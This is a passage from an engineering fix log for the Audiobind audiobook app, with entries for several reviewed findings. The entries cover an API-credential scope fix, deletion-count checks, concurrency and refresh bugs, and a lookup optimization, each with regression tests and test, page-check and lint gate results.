which another worktree holds. Rerun at `8e17570` with a clean tree and a free port
(`VERIFY_PORT=57143`), exit 0:

```
FAILURES: none
```

ruff 0.17.4 (`/opt/data/briefs/tools/ruff_stats_s5.py --base=ad03003`): `Found 1142 errors` at
HEAD and at base, with identical per-rule counts (1048 E501, 26 I001, 20 F401, 16 B905, 15 UP031,
4 F541, ...). There are **zero** `invalid-syntax` findings, and the E501 count is unchanged from
base.

`python3 -m tests.matchbench` was not run. This changes tracker candidate selection
(`tracker.select_candidate`), not `matching.py`, tiering or unit selection, and the bench never
calls the tracker.

### Needs decision

- None was required for the fix. One policy point for the owner: only the row's **structured**
  sequence is compared with the torrent's series field. A position stated only in the row's
  title is already handled by `wrong_product` against the torrent's name, but it is not checked
  against the series field, because a title position is not tied to a series name. Say if you
  want that widened.

## 2026-12-19-web-9 — MED SECURITY — Read-scoped API credentials can access owner account information

- **Target**: `/opt/data/wt-wq-2026-12-19-web-9`, branch `pass/wq-2026-12-19-web-9`, base `6504197`.
- **Source**: review-2026-12-19-web-5c9f92d.md. The cited lines resolve at HEAD: `GET_OWNER_ONLY` and
  `route_scope()`, the `/api/settings-panel` branch of `do_GET`, and `_account_tab()`.
- **Commit**: `10b4e41` (fix, tests and doc). This FIXES.md entry is the second commit.

### Root cause

`GET /api/settings-panel?tab=account` returns `_account_tab()`: `render_account_section()` (the
owner's username) plus `render_api_keys_section()` (every credential's label, id, scope, created and
last-used time). `route_scope()` returned `"read"` for every GET outside
`GET_OWNER_ONLY = ("/api/credentials", "/api/account")`. Its scope could never depend on `?tab=`,
because `_api_key_status()` was given the path after `do_GET` had already removed the query. So a
`read` (or `write`) credential got the panel the owner-only `/api/credentials` GET refuses.

### What changed

- `audiobind/web.py`
  - New `SETTINGS_OWNER_TABS = ("account",)`.
  - For `GET`/`HEAD` on `SETTINGS_PANEL_ROUTE`, `route_scope()` now reads `?tab=` exactly as the
    handler does: the first value from `parse_qs`, stripped and lower-cased, as in
    `render_settings_panel`. It returns `OWNER` for those tabs, so `Account`, ` account `, a
    trailing `/`, or `tab=account&tab=library` cannot slip past.
  - `_api_key_status()` now passes `self.path`, the full request target, to `route_scope()`. That
    function already split off the query itself.
  - Other panels are still plain reads. The owner's session and the legacy password Bearer are
    unchanged: they never go through `route_scope`.
- `tests/test_audit_p6_apikeys.py`
  - `ScopeTests.test_no_credential_gets_the_account_settings_panel`: `read` and `write` credentials
    get 403 on five spellings of the account tab. The body carries neither the username nor any
    `class="ab-key` row. `tab=library` stays 200. The owner session gets 200, and its body includes
    both markers, so the negative checks test something real.
  - `RouteTableTests.test_the_table_only_uses_known_scopes`: four new `route_scope` assertions for
    the panel route.
  - **Fails before, passes after**: with the `web.py` change stashed, both tests FAIL
    (`Ran 30 tests ... FAILED (failures=2)`). With it applied, `Ran 30 tests ... OK`.
- `docs/install.md` (API credentials): neither scope can list credentials or read the Settings →
  Account panel.

### Gate

`python3 -m unittest discover -s tests -q` at `10b4e41`, as a background task with exit code 0. Last lines:

```
----------------------------------------------------------------------
Ran 4679 tests in 1086.748s

OK
```

`python3 docs/verify-page.py`. It was run in-process on a free `VERIFY_PORT` because 8099 may be held
by another worktree. Last lines:

```
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check .`: `ruff` is not on PATH, so this used `briefs/tools/ruff_stats_s5.py --base=6504197`
(ruff 0.17.4). HEAD and base are **identical**: 1142 findings, 1048 E501, 26 I001, 20 F401,
16 B905, 15 UP031, 4 F541, and 2 or fewer each of UP032, B023, W292, UP037, F811, B007 and E741.
There are **0 invalid-syntax** findings and nothing new.

`python3 -m tests.matchbench`: not run. Matching, tiering and unit selection are untouched.

### Needs decision

None for this finding. One related point for the owner:

- The `install.md` scope table still says `read` covers "every `GET` under `/api/`". The paragraph
  under it now lists the exceptions, so the table was left alone (minimal change).

---

<!-- earlier pass: FIXES — pass/wq-2026-12-19-web-7 -->

## 2026-12-19-web-7 — MED BUG — Partial source deletion reports an incorrect number of removed files

- **Target**: `/opt/data/wt-wq-2026-12-19-web-7`, branch `pass/wq-2026-12-19-web-7`, base `2714a09`.
- **Source**: review-2026-12-19-web-5c9f92d.md. The cited block (web.py 14444-14469 at `5c9f92d`) is
  byte-identical at HEAD, where it sits at `audiobind/web.py:14843-14871`.
- **Commit**: `45e5342` (regression tests only; **no code change**). This FIXES.md entry is the second commit.

### Verdict: does not reproduce at HEAD

The finding says `remaining = {f for f in trashed_before if os.path.lexists(f)}` checks the original
paths, which were renamed away. If that were true, survivors under their hidden names would count as
removed. The code does not do that:

- `trashed_before` is built from `source_staged` (web.py:14844).
- `source_staged = staged_entries(source_trash, lib_root, current)` (web.py:14716).
- `staged_entries()` (web.py:12775) keys every entry by its **hidden staging path**:
  `(trash / path.relative_to(target)).relative_to(root)`.
- So `remaining` already counts survivors under their temporary names, and it is measured **before**
  `put_back()` moves them home. That is the order the expected behaviour asks for.

Observed at HEAD with a probe: a 3-target unit (`Foo Part 1..3`, 2 files each) where the second
target's removal fails gives this response:

```
STATUS 500 {'error': 'the source was only partly deleted (2 of 6 files removed) before a file system
error (EACCES; details in the Audiobind log). ...', 'source_partial': True}
TREE .../library/Author ['Bar', 'Foo Part 2', 'Foo Part 3'] []
TREE .../library/Author/Foo Part 2 [] ['01.mp3', '02.mp3']
TREE .../library/Author/Foo Part 3 [] ['01.mp3', '02.mp3']
```

The count is right, both survivors are back under their own names, and no `.audiobind-delete-*` name
is left behind.

### What changed

There is no production change. Two regression tests in `tests/test_delete_errors.py` pin the
behaviour. They wrap the real `remove_trashed` and make call N raise EACCES, so they need no chmod
and also run as root:

- `test_partial_count_is_taken_from_the_staged_names` checks the following:
  - exactly `(2 of 6 files removed)`;
  - one target gone and two restored, each with both files;
  - no hidden staging names left;
  - the row is kept and the output is untouched.
- `test_a_failure_before_any_removal_is_kept_not_partial`: a failure on the first target is a 200
  `source_kept`, not `source_partial`, and all three targets come back whole.

### Fails-before / passes-after (mutation proof)

The code is already right, so a "before" state for these tests has to be made by re-introducing the
bug. `/tmp/web7_mutate.py` applies each mutant to `web.py` in turn, runs `tests.test_delete_errors`,
and restores the file (`restored: True`):

```
== mutant A: count after put_back: exit 1
FAIL: test_a_failure_before_any_removal_is_kept_not_partial ... AssertionError: 500 != 200
FAIL: test_partial_count_is_taken_from_the_staged_names ...
AssertionError: '(2 of 6 files removed)' not found in 'the source was only partly deleted (6 of 6 files removed) ...'
FAIL: test_permission_denied_is_reported_separately_from_read_only ... AssertionError: 500 != 200
FAIL: test_read_only_mount_says_read_only ... AssertionError: 500 != 200
Ran 6 tests  FAILED (failures=4)
== mutant B: count original names: exit 1
(same four failures, same "6 of 6 files removed")
restored: True
```

Mutant A produces exactly the symptom the review predicted ("every file was removed"). The new tests
catch it, and so do two existing tests, so the old suite would also have gone red on it. At HEAD all
6 tests in `tests.test_delete_errors` pass:

```
Ran 6 tests in 3.176s
OK
```

### Gate (run on `45e5342`)

`python3 -m unittest discover -s tests -q` (backgrounded, exit 0):

```
Ran 4678 tests in 1028.648s
OK
```

`python3 docs/verify-page.py`: 8099 was held by another worktree (`OSError: [Errno 98] Address
already in use`), so the script was re-run through runpy with `VERIFY_PORT=53349` (`/tmp/web7_verify.py`).
Last line:

```
FAILURES: none
```

`ruff check .`: `ruff` is not on PATH here. `python3 -I /opt/data/briefs/tools/ruff_stats_s5.py --base=2714a09`
ran ruff 0.17.4 on HEAD and on a `git archive` of the base. The statistics are identical, with
**0 invalid-syntax** and no new E501:

```
=== HEAD working tree                 === base 2714a09
1048 E501  line-too-long              1048 E501
  26 I001  unsorted-imports             26 I001
  20 F401  unused-import                20 F401
  16 B905  zip-without-explicit-strict  16 B905
  15 UP031 printf-string-formatting     15 UP031
   4 F541  f-string-missing-placeholders 4 F541
   2 UP032 / B023 / W292 / UP037 / F811 / B007, 1 E741 (same on both)
Found 1142 errors.                    Found 1142 errors.
```

`python3 -m tests.matchbench` was not run. Nothing in matching, tiering or unit selection changed.

### For the owner (not changed, no decision guessed)

- **The finding is a false positive at HEAD.** The cited code is identical at the reviewed revision
  `5c9f92d`, so the review misread `staged_entries()` rather than finding something fixed since.
- **Adjacent edge case, outside this finding.** When `put_back()` cannot return a survivor (something
  new has appeared at its original name), its return value is dropped at web.py:14859. The file stays
  under its hidden name, and its journal entry is kept for startup recovery. The response still says
  "Nothing else was touched" (partial case) or "source kept" (zero-removed case). Neither answer
  mentions a file now parked under a hidden name. Changing that wording or status is a product call,
  so it is left as is.

# FIXES — pass/wq-2026-12-19-web-5

## 2026-12-19-web-5 — MED BUG — Concurrent metadata edits can erase corrections or resurrect deleted rows

- **Target** `/opt/data/wt-wq-2026-12-19-web-5`, branch `pass/wq-2026-12-19-web-5`, base `ed3ebda`.
- **Source** review-2026-12-19-web-5c9f92d.md.
- **Fix commit** `c5d7ad4`. This FIXES.md entry is the second commit.

### What was wrong

At base, `set_meta` in `audiobind/web.py` ran as five separate steps, with no writer claim held:

1. `state.get(rel)` existence check.
2. `get_overrides()` to compute `before`.
3. `set_overrides()`, an `INSERT … ON CONFLICT DO UPDATE` upsert.
4. `lock_fields()` in its own transaction.
5. `unlock_field()` once per removed field, each in its own transaction.

Any other request could run between those steps, which caused two failures:

- **Erased correction.** Save A clears the title while save B sets one. B can land after A's
  upsert and before A's unlock. A's `unlock_field("title")` then drops B's new correction and
  lock, but B has already been told "saved and locked".
- **Resurrected row.** A delete between the check and the upsert means the upsert re-creates the
  deleted book as a bare `review` row with the overrides on it.

### What changed

- `State.save_overrides(path, data, custom)` (state.py) does all of the following in one
  `BEGIN IMMEDIATE` under `self._lock`:
  - reads the stored corrections;
  - **updates** the row (it never inserts it);
  - locks the `custom` fields;
  - unlocks each field that had a correction before and does not now.

  It returns the locked set, or `None` when the row is missing, and the handler turns `None` into
  the existing 404.
- To share code with those steps, the bodies of `lock_fields()` and `unlock_field()` moved
  unchanged into `_lock_fields_locked()` and `_unlock_field_locked()`. The public methods keep
  their signatures and behaviour.
- `set_meta` and `unlock` run under `state.unit_writer(rel)`, the same per-book claim used by
  delete, convert and audit. While another request or run holds the book, they return a 409 with
  `WriterBusy`'s message, the same shape as `dismiss_publication_quarantine`.
- `set_overrides()` is unchanged. Tests still use it, and no app code calls it now.

### Fails-before / passes-after

The new tests are in `tests/test_overrides.py`, class `TestConcurrentMetadataSaves` (4 tests),
and run against the real HTTP endpoint:

- `test_an_overlapping_save_never_loses_its_correction_to_the_other_ones_unlock`: save B is fired
  from inside save A, at the point where the old code had written `{}` and not yet unlocked.
- `test_a_save_racing_a_delete_does_not_recreate_the_book`: the row is deleted after the handler
  has read the form and before anything is written.
- `test_save_overrides_locks_unlocks_and_refuses_a_missing_row`: tests the state method directly.
- `test_a_save_while_another_run_holds_the_book_is_refused`: a save while the claim is held is a
  409 and writes nothing.

These four tests were run against the base `web.py`/`state.py`, swapped in temporarily and then
restored:

```
FAIL: test_an_overlapping_save_never_loses_its_correction_to_the_other_ones_unlock
AssertionError: Tuples differ: ({}, set()) != ({'title': 'From B'}, {'title'})
FAIL: test_a_save_racing_a_delete_does_not_recreate_the_book
AssertionError: 200 != 404 : {'ok': True, 'unit': 'Lewis/Moneyball', 'custom': ['title'], 'locked': ['title'], ...}
FAIL: test_a_save_while_another_run_holds_the_book_is_refused
AssertionError: 200 != 409 : {'ok': True, ...}
ERROR: test_save_overrides_locks_unlocks_and_refuses_a_missing_row
AttributeError: 'State' object has no attribute 'save_overrides'.
Ran 4 tests in 2.083s
FAILED (failures=3, errors=1)
```

The first failure is the reported bug: B got a 200 "saved and locked", and the book ends with no
correction and no lock. With the fix, `python3 -m unittest tests.test_overrides -q` gives
`Ran 31 tests in 2.725s` / `OK`.

### Needs decision (owner)

- **A metadata save or unlock is refused (409) while the book is converting.** The brief asks for
  the per-unit writer claim, and that claim is held for a book's whole audit and convert
  (`pipeline.py` `convert()` / `process_unit()`). So while an encode runs, Save on that book gets
  "another run is working on this book" instead of being stored for the next conversion. At base
  the edit was accepted during an encode, but the running encode had already read its overrides,
  so that edit only took effect next time. The 409 does not lose any data: the editor shows the
  error and keeps the typed values. If edits should be accepted during an encode, the
  single-transaction `save_overrides()` already prevents both reported races without the claim,
  and the `unit_writer` wrapper in `set_meta` / `unlock` can be dropped. That choice is the
  owner's.

### Gate

Run on fix commit `c5d7ad4`.

`python3 -m unittest discover -s tests -q` (tail):

```
wishlist watcher: the tracker could not be reached (AssertionError); backing off 60s
----------------------------------------------------------------------
Ran 4674 tests in 1040.858s

OK
```

`python3 docs/verify-page.py`: port 8099 was held by another worktree, so it was run in-process
with `VERIFY_PORT=18517` (runpy). Tail:

```
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check .`: ruff is not on PATH here, so it was run with
`python3 -I /opt/data/briefs/tools/ruff_stats_s5.py --base=HEAD` (ruff 0.17.4). Before commit, the
worktree and the base archive gave identical statistics: `Found 1142 errors.`, 1048 E501, 26 I001,
20 F401, 16 B905, 15 UP031, 4 F541, … and **0 invalid-syntax**. No new findings.

`python3 -m tests.matchbench` was not run because matching, tiering and unit selection are
untouched.

## 2026-12-19-web-4 — MED BUG — Overlapping library and output folders are presented as a conversion stop without enforcing one

- **Target** `/opt/data/wt-wq-2026-12-19-web-4`, branch `pass/wq-2026-12-19-web-4`, base `d46db35`.
- **Source** review-2026-12-19-web-5c9f92d.md.
- **Status** Already fixed at HEAD by `dcd9346` (2026-12-17-support-9), so this pass changes no code.
  This FIXES.md entry is the only commit. The gate passes.

### Finding vs HEAD

The review quotes `if self.library_root.resolve() == self.output_root.resolve():`, the old
equality-only check. At HEAD, `audiobind/config.py` `Config.preflight()` resolves both roots and
then does three things:

- refuses `library == output`;
- refuses `output.is_relative_to(library) or library.is_relative_to(output)` with
  "must not be nested inside one another";
- only after both checks, runs `ensure_dirs()` and the write probe.

`git merge-base --is-ancestor dcd9346 HEAD` confirms it. So a nested pair stops the process
before any directory is made or any probe file is written. This is exactly the behaviour the
finding asks for.

How the Settings tile's claim ("so nothing is converted until they are apart") is now enforced:

- `cli.main()` calls `CONFIG.preflight()` for every command except `version`, `health` and
  `reset-password`, and exits 2 on failure.
- The container runs `CMD ["daemon"]`, which goes through that path, so the daemon never starts
  with nested roots.
- `OUTPUT_ROOT` / `LIBRARY_ROOT` come only from the environment. They are not Settings overrides
  in `_EFFECTIVE`, so they cannot become nested at runtime.
- The Overview tile's `_inside()` test (`a == b or b in a.parents`) is the same relation as
  `preflight()`'s `is_relative_to` in both directions.

### Fails-before / passes-after proof

`tests/test_config_preflight.py` (from `dcd9346`) covers:

- output inside library;
- output symlinked into library;
- library inside output;
- a sibling with a shared name prefix, which must be accepted.

Each rejection test also asserts that nothing was created or written. I ran HEAD's test file
against an archive of the code before the fix (`/tmp/web4_before.py`):

```
ref=dcd9346^
FAIL: test_library_inside_output_is_rejected_before_writing
FAIL: test_output_inside_library_is_rejected_before_writing
FAIL: test_output_symlinked_into_library_is_rejected
Ran 9 tests in 0.029s
FAILED (failures=3)
ref=HEAD
Ran 9 tests in 0.023s
OK
```

### Gate (on this branch, tree identical to `d46db35` apart from this file)

- `python3 -m unittest discover -s tests -q`
  ```
  Ran 4670 tests in 1035.083s

  OK
  ```
- `python3 docs/verify-page.py`, run through runpy with `VERIFY_PORT` set to a free port because
  8099 was held by another worktree:
  ```
    ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

  FAILURES: none
  ```
- `ruff check .`: `ruff` is not on PATH here, so I ran ruff 0.17.4 through
  `briefs/tools/ruff_stats_s5.py --base=HEAD`. The worktree and base are identical: 1142 findings,
  1048 E501 (baseline 1132), 26 I001, 20 F401, 16 B905, 4 F541, **0 invalid-syntax**.
- `tests.matchbench`: not required, because no change touches matching, tiering or unit selection.

### Needs decision

None. The brief's "verified against HEAD" note and its evidence quote predate `dcd9346`. The owner
may want to close this finding as a duplicate of 2026-12-17-support-9.

---

# FIXES — pass/wq-2026-12-19-web-13

## 2026-12-19-web-13 — MED PERF — Manual actions traverse the entire library before queue admission

- **Target** `/opt/data/wt-wq-2026-12-19-web-13`, branch `pass/wq-2026-12-19-web-13`, base `95bba81`.
- **Source** review-2026-12-19-web-5c9f92d.md.
- **Status** Fixed in `1a49506`, and the gate passes on that commit.

### Root cause

`units.find_unit()` ran `discover_units()` over the whole library root, which calls `os.walk` and
reads audio in every folder, and then kept the one unit with the matching `rel_path`. `web._prepare_manual()` calls it
(through `ingest.find_any_unit()`) on the HTTP request thread for every Retry, Re-check, Choose
edition, Convert anyway or Replace. That runs before `MANUAL_QUEUE.admit()`, so a request the full
waiting list then refused with 429 had still walked the whole library. `ingest.find_ingest_unit()`
did the same over the watch folder.

### Changes

- `audiobind/units.py`: `find_unit()` now locates the unit directly. `group()` only groups a
  folder with its siblings, so the unit for `rel` depends on just two things: the folders under
  its own parent, and whether that parent has audio of its own. The key names a source path P.
  A single folder's parent is P's parent, and a grouped unit's parent is P. The new
  `_scoped_leaves()` lists only those two folders. It reaches them one step at a time by matching
  names in the parent's listing, the way `os.walk` does, so hidden, ignored, symlinked or
  unreadable steps still find nothing. The caller keeps only units whose parent was read in
  full, then names them with the unchanged `_name_units()`. The new
  `find_ingest_unit_under()` does the same for the watch-folder layout.
- `audiobind/ingest.py`: `find_ingest_unit()` uses `find_ingest_unit_under()`.
- The scan (`discover_units` / `discover_ingest_units`), grouping, naming and the web handler
  are unchanged. Every caller of `find_unit` gets the faster lookup, including
  `pipeline.find_source_alias()`.

### Regression tests

`tests/test_web13_scoped_find.py` (10 tests):

- Equivalence: for every unit the full walk finds, `find_unit()` returns an identical
  `BookUnit` (`==`). The test library covers single folders, unshared CD sets, a shared parent
  with its own audio, two part sets in one parent, `Vol` books, an uneven "part" pair, loose root
  files grouped with a part folder at the root, literal `#` keys (`././`), `ingest:`-looking names
  (`./`), a hash name with buckets, hidden, ignored and symlinked folders, a root holding only CD
  folders (keyed on the root's name), and trailing-slash and relative roots. The watch folder
  gets the same equivalence check.
- Keys the walk never produces find nothing either way: `..`, absolute paths, symlinks, hidden,
  ignored, members of a group, `A//B`, a trailing `/`, `.`, `""`.
- Perf: `find_unit("Author/Book")` reads at most 3 folders and none of the 30 other books, and
  `units.discover` is never called.
- HTTP: with capacity 0 and the one slot taken, the 429-refused Retry calls `units.discover`
  zero times and reads no folder under the other 20-book author. An admitted Retry still starts
  the right unit.

Before the fix (HEAD `95bba81` from `git archive`, plus a full-walk stand-in for the new
`find_ingest_unit_under` name so the module imports):

```text
FAIL: test_a_refused_action_reads_only_its_own_book (tests.test_web13_scoped_find.ManualActionDoesNotWalkTheLibraryTests.test_a_refused_action_reads_only_its_own_book)
AssertionError: Lists differ: ['/tmp/tmpyljpgx8v/library'] != []
FAIL: test_find_unit_reads_no_other_author (tests.test_web13_scoped_find.ScopedFindReadsOneCornerTests.test_find_unit_reads_no_other_author)
AssertionError: walked the library
Ran 10 tests in 2.525s
FAILED (failures=2)
```

The 8 equivalence tests pass on both trees, as they must: on the old code, the lookup simply is the full walk.

Timing on a synthetic local-disk library of 2,000 books (200 authors × 10), one lookup:
`full walk 928.9 ms, scoped 5.80 ms, same unit: True`. On the NAS mount the walk costs more.

### Gate (on `1a49506`)

```text
$ python3 -m unittest discover -s tests -q
Ran 4670 tests in 1031.941s
OK

$ python3 docs/verify-page.py      # port 8099 was held by another worktree; run via runpy with VERIFY_PORT=8213
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ ruff check . --statistics        # via briefs/tools/ruff_stats_s5.py --base=HEAD (ruff off PATH)
worktree: 1048 E501 ... Found 1142 errors.  invalid-syntax: 0
base:     1048 E501 ... Found 1142 errors.  invalid-syntax: 0   (identical, no new findings)
```

`python3 -m tests.matchbench` was not run. Matching, tiering and the scan's unit selection are
unchanged. Only the single-key lookup changed, the equivalence tests pin it to the old answer,
and the bench never calls `units.group()` anyway.

### Needs decision

None. One edge case worth knowing: the old lookup and the new one both read the disk at request
time, so a folder that changes during the request can give a different answer. That was already
true and is unchanged.

---

# FIXES — pass/wq-2026-12-19-web-12

## 2026-12-19-web-12 — MED — Library search results remain stale indefinitely

- **Target** `/opt/data/wt-wq-2026-12-19-web-12`, branch `pass/wq-2026-12-19-web-12`, base `b8d7279`.
- **Source** review-2026-12-19-web-5c9f92d.md.
- **Status** Fixed. The implementation commit `f387404` passed the gate, then this report-only
  amendment folded the evidence into the single finding commit.

### Changes

- `audiobind/web.py`: `abBusy()` now defers refreshes for focused inputs, book windows, menus
  and modal confirmations. The shared reload helper also protects open native dialogs. Removing
  the nonempty-search check lets both the revision watcher and the completed-encode card
  trigger refreshes once the operator leaves the search box or closes the dialog.
- The existing reload-position snapshot (`abKeepPlace` / `abRestorePlace`) now also saves and
  restores the exact search box value, including an empty string. This preserves local edits
  even when the reloaded URL already contains a submitted `q`. The existing search input
  handler and filter initialization still apply the words to the new rows.
- `docs/using.md` describes when background refreshes resume and how search text is retained.

### Regression tests

`tests/test_library_search_refresh.py` executes the actual page and navigation functions in Node.
It covers a pending revision while the search is focused or a dialog/menu is open, an idle search
with a finished encode card, and restoring edited or cleared text over a submitted search.

Before the fix (base script constants taken from `git show b8d7279:audiobind/web.py`):

```text
FAIL: test_finished_encode_card_reloads_with_an_idle_search (tests.test_library_search_refresh.LibrarySearchRefreshTests.test_finished_encode_card_reloads_with_an_idle_search)
FAIL: test_reload_restores_local_edits_to_a_submitted_search (tests.test_library_search_refresh.LibrarySearchRefreshTests.test_reload_restores_local_edits_to_a_submitted_search)
FAIL: test_revision_change_waits_for_editing_and_dialogs_then_reloads_filtered_results (tests.test_library_search_refresh.LibrarySearchRefreshTests.test_revision_change_waits_for_editing_and_dialogs_then_reloads_filtered_results)
Ran 3 tests in 0.064s
FAILED (failures=3)
```

Both refresh tests reported `0 !== 1` (zero reloads); the restore test retained `Dune` instead of
`Dune Messiah`.

After the fix, the new tests plus `tests.test_one_state_poll`, `tests.test_delete_modal_lock`
and `tests.test_page_assets` ran together:

```text
----------------------------------------------------------------------
Ran 17 tests in 0.209s

OK
```

### Gate (run after commit `f387404`)

`python3 -m unittest discover -s tests -q` — exit 0:

```text
----------------------------------------------------------------------
Ran 4660 tests in 1033.982s

OK
```

`VERIFY_PORT=44305 python3 docs/verify-page.py` — exit 0. The real server used a throwaway database
and available loopback port. 249 `ok` checks, final line:

```text
FAILURES: none
```

`ruff check .` — exit 1 due to the existing baseline. Statistics from the same Ruff 0.17.8 binary
(`/tmp/support4-lint/bin/ruff`) on the base and fix:

```text
1048	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  20	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	UP032	[*] str-format
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
Found 1142 errors.
[*] 58 fixable with `--fix` (22 unsafe fixes available with `--fix --unsafe-fixes`).
```

Comparing the diagnostics by path, code, message and source line yielded:

```text
Baseline findings: 1142
Current findings: 1142
New diagnostics: 0
Removed diagnostics: 0
Invalid-syntax: 0
New E501: 0
```

The lint gate meets the baseline requirement in AGENTS.md. Matching, tiering and unit selection
were untouched, so the match bench was unnecessary. Raw logs are in `/tmp/audiobind-web12-gate/`
(`unittest.log`, `verify.log`, `ruff.log`, `ruff-before.json`, `ruff-after.json`, and regression logs).

### Needs decision

None.

---

# FIXES — pass/wq-2026-12-19-web-11

## 2026-12-19-web-11 — MED — Applying a tracker preset preserves an obsolete session verdict

- **Target** `/opt/data/wt-wq-2026-12-19-web-11`, branch `pass/wq-2026-12-19-web-11`, base `a27b765`.
- **Source** review-2026-12-19-web-5c9f92d.md.
- **Status** Fixed in commit `53ad5ce`. FIXES.md is in a separate commit.

### What the brief cited vs. what HEAD has

- The line numbers have moved since the brief was built.
  - The brief's 14653-14658 is `_tracker_settings_saved`, now at `audiobind/web.py` 15039-15044.
  - The brief's 15098-15102 is the write in `_handle_watcher_preset`, now at 15495-15505.
- The evidence still holds at the base. The preset handler wrote tracker settings and called only
  `WATCHER.settings_changed`.
  - So the backoff was not reset.
  - A stored "signed in" verdict for the old endpoints survived. The Connection row kept showing it for a
    configuration that had never been tested.

### Change (`audiobind/web.py`, `_handle_watcher_preset`)

- It now takes `watcher.tracker_effective_values()` before the one-transaction write, then calls
  `self._tracker_settings_saved(tracker_before)` after `set_effective`. This is the same handling Save and
  Reset-to-container use: the backoff always resets, and the verdict is forgotten only when an effective tracker
  value changed.
- Nothing changes when the preset writes nothing: a 409 waiting for confirm, or every value already in use.
- Every preset field (`preset.FILLABLE`) is in `watcher.TRACKER_CLIENT_SETTINGS`, so the "touches a tracker
  key" guard is always true here.
- A preset never writes a client-connection key, so `client_settings_changed` is not needed.
- `docs/using.md` (Connection row paragraph): this paragraph said "Saving anything else about the tracker ... never
  erases a verdict". The code and `tests/test_session_proof.py::test_a_save_that_changes_another_tracker_key_forgets_it`
  say otherwise, so I corrected it and added the preset case.

### Test

`tests/test_preset_tracker_change.py` (new) has 3 cases. Each case starts with a live server, a stored verdict and
an armed backoff.

- `test_a_preset_that_changes_an_endpoint_forgets_the_verdict_and_the_backoff`: **fails before** the fix and
  passes after.
- `test_a_preset_waiting_for_confirm_changes_nothing`: guard, passes both before and after.
- `test_a_preset_with_only_the_values_in_use_keeps_the_verdict`: guard, passes both before and after.

Before the fix (`git checkout HEAD~1 -- audiobind/web.py`, then the new test, then restore):

```
FAIL: test_a_preset_that_changes_an_endpoint_forgets_the_verdict_and_the_backoff (tests.test_preset_tracker_change.PresetForgetsObsoleteVerdict.test_a_preset_that_changes_an_endpoint_forgets_the_verdict_and_the_backoff)
AssertionError: 'signed_in' != 'unknown'
Ran 3 tests in 1.571s
FAILED (failures=1)
```

After: `Ran 3 tests in 1.559s` / `OK`.

### Gate

- **Full suite** `python3 -m unittest discover -s tests -q`, exit 0:

  ```
  Ran 4657 tests in 1040.849s

  OK
  ```

  - It ran on the fix's code. `web.py` and the tests are byte-identical to `53ad5ce`.
  - After the suite started, only a test comment was shortened (for E501) and `docs/using.md` was edited.
    Neither is code the suite runs.
- **verify-page** on `53ad5ce`, through runpy with `VERIFY_PORT=8212` because 8099 was held by another worktree
  (`Errno 98`). The run listed 249 `ok` checks and ended:

  ```
  FAILURES: none
  ```

- **ruff** (`ruff check . --statistics`, via `briefs/tools/ruff_stats_s5.py --base=a27b765`): the worktree and
  the base are identical.

  ```
  1048 E501 · 26 I001 · 20 F401 · 16 B905 · 4 F541 · Found 1142 errors   (HEAD)
  1048 E501 · 26 I001 · 20 F401 · 16 B905 · 4 F541 · Found 1142 errors   (base a27b765)
  ```

  - There are no `invalid-syntax` findings.
  - The first draft of the test had one 111-column line. It was fixed before the final commit.
- **matchbench**: not run. Nothing in matching, tiering or unit selection changed.

### Needs decision

- None.

---

# FIXES — pass/wq-2026-12-19-web-10

## 2026-12-19-web-10 — MED — Settings edited during a save can be silently lost

- **Target** `/opt/data/wt-wq-2026-12-19-web-10`, branch `pass/wq-2026-12-19-web-10`, base `c4452dc`.
- **Source** review-2026-12-19-web-5c9f92d.md.
- **Status** Fixed in commit `e5f4544`. FIXES.md is in a separate commit.

### What the brief cited vs. what HEAD has

- The review ran at `5c9f92d`. There, `abSaveSettings` ended its reply handler with
  `el.dataset.initial = el.value` for every submitted key, which is the evidence line.
- `f86f327` (2026-12-17-ux-4, "preserve edits made while saving settings") landed after the review and is an
  ancestor of HEAD.
  - It already makes `abSaveSettings` record a `submitted` map and acknowledge only those values.
  - `tests/test_settings_save_inflight.py` covers it.
- At HEAD, `web.py` 3928-3941 / 3956-3973 are the toast helper, `abSettingValue` and the start of
  `abSaveSettings`. That save is correct, so I left it unchanged.
- The same defect was still present in two other places that set `data-initial` when the reply arrives. Those
  are what this commit fixes.

### Changes (`audiobind/web.py`)

1. **Setup guide, step 4: `abWizTrackerSave`** (`WIZARD_SCRIPT`).
   - On success it used to set `data-initial = el.value.trim()` on **every** tracker box, including boxes it
     had not sent. It also emptied the session box unconditionally.
   - So a value typed while the save was pending was marked saved, and the next Save and test skipped it. A
     cookie typed meanwhile was wiped.
   - Now it records a `submitted` map (box → value sent). The reply sets the baseline only for sent boxes, to
     the trimmed value that was actually sent.
   - It empties a session box only if the box still holds the cookie that was sent.
2. **Settings > Reset: `abResetSettings`** (`SETTINGS_SCRIPT`).
   - On success it used to overwrite every reset control with the environment value and mark it clean. That
     included a control edited while the request was pending.
   - Now it snapshots values when Reset is pressed. An edited control keeps the edit, gets the environment
     value as its baseline, and so stays dirty.
   - The feedback adds " - unsaved changes remain", matching `abSaveSettings`.
- `docs/using.md`: the ux-4 sentence now says it applies to Reset and the guide's tracker step too.

### Test

`tests/test_save_inflight_web10.py` (new). It runs the real functions, extracted with `function_source`,
under node with a request held open while boxes change. It has 8 cases:

- 4 fail before the fix: box changed mid-save, unsent box edited mid-save, session typed mid-save, and Reset
  with a box edited mid-reset.
- 4 are guards that pass both before and after: trimmed value is the baseline, unchanged session is emptied,
  refused save keeps the old baseline, and an unedited Reset box shows the env value.

Before the fix (on `c4452dc`'s web.py):

```
FAIL: test_box_edited_while_resetting_keeps_the_edit_against_the_new_baseline
